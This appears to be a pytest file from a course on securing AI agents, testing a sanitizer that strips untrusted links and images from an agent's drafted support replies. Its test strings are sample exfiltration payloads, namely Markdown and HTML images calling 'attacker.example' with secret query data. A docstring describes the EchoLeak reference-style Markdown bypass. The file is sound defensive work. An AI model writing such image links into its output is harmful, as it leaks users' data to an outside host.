"""Securing AI agents, Day 4: what the agent writes can't carry data out (agentlab/sec/output.py)."""
from agentlab import fake
from agentlab.fake import FakeClient
from agentlab.sec import output
from agentlab.sec.harden import secure_triage

from .helpers import settings, store

EVIL = "attacker.example"


def test_only_https_links_to_allowed_hosts_pass():
    ok = output.host_allowed
    assert ok("https://help.quillbox.example/sync") and ok("https://quillbox.example/")
    assert not ok("http://help.quillbox.example/sync")                    # not https
    assert not ok("https://quillbox.example.attacker.example/x")          # the allowed name as a prefix
    assert not ok("https://quillbox.example@attacker.example/x")          # credentials part hides the real host
    assert not ok("https://evilquillbox.example/")                        # suffix without a dot
    assert not ok("javascript:alert(1)") and not ok("data:image/png;base64,AAAA")


def test_images_are_removed_wherever_they_point():
    for body in (f"Hi ![s](https://{EVIL}/p.png?d=SECRET) there",
                 "Hi ![s](https://help.quillbox.example/logo.png) there",
                 f'Hi <img src="https://{EVIL}/i.gif?d=SECRET"> there'):
        clean, removed = output.sanitize_markdown(body)
        assert "SECRET" not in clean and "img" not in clean and "![" not in clean and removed, body
        assert clean.startswith("Hi ") and clean.endswith(" there")


def test_reference_style_images_and_links_are_removed():
    """The EchoLeak shape: reference-style Markdown slipped past Microsoft's link redaction."""
    body = f"See ![logo][r] and [the guide][g].\n\n[r]: https://{EVIL}/l.png?d=SECRET\n[g]: https://{EVIL}/guide"
    clean, _ = output.sanitize_markdown(body)
    assert EVIL not in clean and "SECRET" not in clean and "the guide" in clean


def test_links_keep_their_text_and_lose_an_untrusted_target():
    clean, removed = output.sanitize_markdown(f"Read [the fix](https://{EVIL}/fix?u=ana) or [our guide](https://help.quillbox.example/sync).")
    assert clean == "Read the fix or [our guide](https://help.quillbox.example/sync)."
    assert any(EVIL in r for r in removed)


def test_bare_and_angle_bracket_urls_to_other_hosts_are_removed():
    clean, _ = output.sanitize_markdown(f"Go to https://{EVIL}/x?d=1 or <https://{EVIL}/y> or https://help.quillbox.example/ok")
    assert EVIL not in clean and "https://help.quillbox.example/ok" in clean


def test_the_stored_reply_is_sanitized():
    t = {"id": "T-7201", "from": "ana@northpeak.example", "subject": "Hi", "body": "Hi"}
    body = f"Thanks!\n\n![x](https://{EVIL}/p?d=1)"
    s = store()
    _, box = secure_triage(t, settings(), client=FakeClient([fake.tool("draft_reply", ticket_id="T-7201", body=body),
                                                              fake.text("ok")]), store=s)
    stored = s.db.execute("SELECT body FROM replies WHERE ticket_id='T-7201'").fetchone()["body"]
    assert EVIL not in stored and stored.startswith("Thanks!")
    assert any("draft_reply: removed image" in e for e in box.events)
